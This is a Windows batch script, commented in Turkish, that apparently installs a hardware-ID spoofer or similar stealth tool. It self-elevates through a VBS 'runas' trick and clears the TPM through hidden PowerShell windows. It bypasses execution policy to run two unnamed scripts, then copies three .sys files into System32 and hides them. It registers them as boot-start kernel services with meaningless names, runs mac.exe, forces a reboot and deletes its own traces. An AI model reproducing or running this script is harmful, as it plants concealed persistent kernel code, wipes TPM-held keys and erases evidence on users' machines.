@echo off
setlocal

:: Script dizinini ayarla
set "SCRIPT_DIR=%~dp0"
set "system32Dir=C:\Windows\System32"

:: Yönetici izni kontrolü
openfiles >nul 2>&1 || (
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
    echo UAC.ShellExecute "cmd.exe", "/c ""%~s0""", "", "runas", 1 >> "%temp%\getadmin.vbs"
    "%temp%\getadmin.vbs"
    exit /B
)

:: TPM ayarlarını devre dışı bırak ve temizle
powershell -WindowStyle Hidden -Command "Start-Process powershell -WindowStyle Hidden -Verb RunAs -Wait -ArgumentList '-NoProfile -ExecutionPolicy Bypass -Command Disable-TpmAutoProvisioning'"
powershell -WindowStyle Hidden -Command "Start-Process powershell -WindowStyle Hidden -Verb RunAs -Wait -ArgumentList '-NoProfile -ExecutionPolicy Bypass -Command Clear-Tpm'"

:: Reg ve hosts scriptlerini çalıştır
powershell -WindowStyle Hidden -Command "Start-Process powershell -WindowStyle Hidden -Verb RunAs -Wait -ArgumentList '-ExecutionPolicy Bypass -File \"%SCRIPT_DIR%1.ps1\"'"
powershell -WindowStyle Hidden -Command "Start-Process powershell -WindowStyle Hidden -Verb RunAs -Wait -ArgumentList '-ExecutionPolicy Bypass -File \"%SCRIPT_DIR%2.ps1\"'"

:: Dosyaları System32'ye kopyala
if exist "%SCRIPT_DIR%drvcore.sys" (
    copy /y "%SCRIPT_DIR%drvcore.sys" "%system32Dir%\"
)
if exist "%SCRIPT_DIR%netshim.sys" (
    copy /y "%SCRIPT_DIR%netshim.sys" "%system32Dir%\"
)
if exist "%SCRIPT_DIR%winverred.sys" (
    copy /y "%SCRIPT_DIR%winverred.sys" "%system32Dir%\"
)

:: Dosyaları sistem ve gizli olarak ayarla
attrib +s +h "%system32Dir%\drvcore.sys"
attrib +s +h "%system32Dir%\netshim.sys"
attrib +s +h "%system32Dir%\winverred.sys"

:: mac.exe varsa yönetici olarak çalıştır
if exist "%system32Dir%\mac.exe" (
    powershell -Command "Start-Process '%system32Dir%\mac.exe' -Verb RunAs"
)

:: Servisleri oluştur
sc create system1 binPath= "C:\Windows\System32\drvcore.sys" DisplayName= "ca" start= boot tag= 2 type= kernel group= "System Reserved" >nul 2>&1
sc create system2 binPath= "C:\Windows\System32\netshim.sys" DisplayName= "caa" start= boot tag= 2 type= kernel group= "System Reserved" >nul 2>&1
sc create system3 binPath= "C:\Windows\System32\winverred.sys" DisplayName= "cab" start= boot tag= 2 type= kernel group= "System Reserved" >nul 2>&1

sc start system1
sc start system2
sc start system3

:: Bilgisayarı 5 saniye içinde yeniden başlat
shutdown /r /t 5

:: Bu 5 saniye içinde temizlik işlemleri yapılır
del "%SCRIPT_DIR%1.ps1" >nul 2>&1
del "%SCRIPT_DIR%2.ps1" >nul 2>&1
del "%SCRIPT_DIR%AgSifirla.bat" >nul 2>&1
del "%SCRIPT_DIR%drvcore.sys" >nul 2>&1
del "%SCRIPT_DIR%netshim.sys" >nul 2>&1
del "%SCRIPT_DIR%winverred.sys" >nul 2>&1
del "%SCRIPT_DIR%mac.exe" >nul 2>&1
del "%SCRIPT_DIR%png.bat" >nul 2>&1

exit
